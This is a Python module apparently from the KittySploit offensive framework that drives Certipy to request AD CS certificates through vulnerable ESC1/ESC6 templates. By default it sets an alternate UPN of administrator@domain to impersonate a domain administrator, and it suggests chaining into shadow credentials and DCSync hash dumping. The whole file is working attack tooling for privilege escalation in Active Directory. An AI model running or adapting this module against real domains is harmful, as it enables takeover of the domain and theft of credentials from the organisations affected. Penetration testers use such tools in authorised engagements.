#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Request AD CS certificate via Certipy against ESC1/ESC6 templates (subprocess)."""

from __future__ import annotations

import json
from pathlib import Path

from kittysploit import *
from lib.protocols.ldap.adcs_esc import CertipyPostMixin
from lib.protocols.ldap.ldap_post_client import LdapPostClient


class Module(Post, LdapPostClient, CertipyPostMixin):
    __info__ = {
        "name": "AD CS vulnerable certificate request (Certipy)",
        "description": (
            "Chains adcs_templates ESC findings into Certipy req for ESC1 (alt UPN) "
            "or ESC6 SAN templates. Certipy runs as subprocess only."
        ),
        "author": "KittySploit Team",
        "session_type": SessionType.LDAP,
        "tags": ["ad", "ldap", "adcs", "certipy", "esc1", "esc6"],
        "agent": {
            "risk": "critical",
            "approval_required": True,
            "chain": {
                "consumes_capabilities": ["adcs_enrollment_url", "adcs_misconfig"],
                "suggested_followups": [
                    "post/ldap/shadow_credentials_auto",
                    "post/ldap/manage/dcsync_hashes",
                ],
            },
        },
    }

    esc = OptChoice("ESC1", "Misconfiguration class to target", False, choices=["ESC1", "ESC6"])
    template = OptString("", "Certificate template (empty = auto from session/findings)", False)
    ca = OptString("", "CA common name (CN=)", True)
    alt_upn = OptString("", "Alternate UPN / SAN for ESC1 (e.g. administrator@corp.local)", False)
    domain = OptString("", "AD DNS domain", False)
    username = OptString("", "Auth user (default: LDAP bind user)", False)
    password = OptString("", "Password", False)
    nt_hash = OptString("", "NT hash for -hashes", False)
    dc_ip = OptString("", "DC IP for Certipy -dc-ip", False)
    target = OptString("", "Enrollment target hostname", False)
    certipy_binary = OptString("certipy-ad", "Certipy CLI", False)
    krb5_ccache = OptString("", "KRB5CCNAME path for -k", False)
    kccache = OptString("", "Alias for krb5_ccache", False)
    use_kerberos = OptBool(False, "Pass -k to Certipy", False)
    no_pass = OptBool(False, "Pass -no-pass", False)
    findings_json = OptString("", "JSON export from post/ldap/gather/adcs_templates", False)
    dry_run = OptBool(True, "Print Certipy command only", False)
    timeout = OptInteger(240, "Subprocess timeout", False)

    def _load_findings(self):
        path = str(self.findings_json or "").strip()
        if not path:
            return []
        p = Path(self.output_dir_path(path)) if hasattr(self, "output_dir_path") else Path(path)
        if not p.is_file():
            return []
        try:
            data = json.loads(p.read_text(encoding="utf-8", errors="replace"))
        except json.JSONDecodeError:
            return []
        if isinstance(data, dict):
            return list(data.get("findings") or [])
        return []

    def run(self):
        try:
            conn = self.get_ldap_connection()
            _ = conn
            findings = self._load_findings()
            dom = self.domain
            pick = self.pick_template(findings, esc=str(self.esc or "ESC1"), prefer_template=str(self.template or ""))
            template = str(self.template or "").strip() or (pick or {}).get("template") or ""
            if not template:
                print_error("No template resolved — set template= or export_json from adcs_templates")
                return False

            ca = str(self.ca or "").strip()
            if not ca:
                print_error("Set ca= (enrollment service CN)")
                return False

            alt = str(self.alt_upn or "").strip()
            if str(self.esc or "").upper() == "ESC1" and not alt:
                alt = f"administrator@{dom or 'corp.local'}"
                print_warning(f"ESC1: default alt_upn={alt}")

            if not self.username:
                self.username = self.ldap_bind_username()

            argv = self.certipy_request_argv(
                ca=ca,
                template=template,
                alt_upn=alt,
                target=str(self.target or ""),
            )
            ok, output = self.run_certipy(argv, dry_run=bool(self.dry_run), timeout=int(self.timeout or 240))
            if output:
                print_info(output[-3000:])
            if ok:
                print_success("Certipy request step finished")
            return self.module_result(success=ok, data={"template": template, "esc": self.esc})
        except FileNotFoundError as exc:
            print_error(str(exc))
            return False
        except Exception as exc:
            print_error(f"AD CS request failed: {exc}")
            return False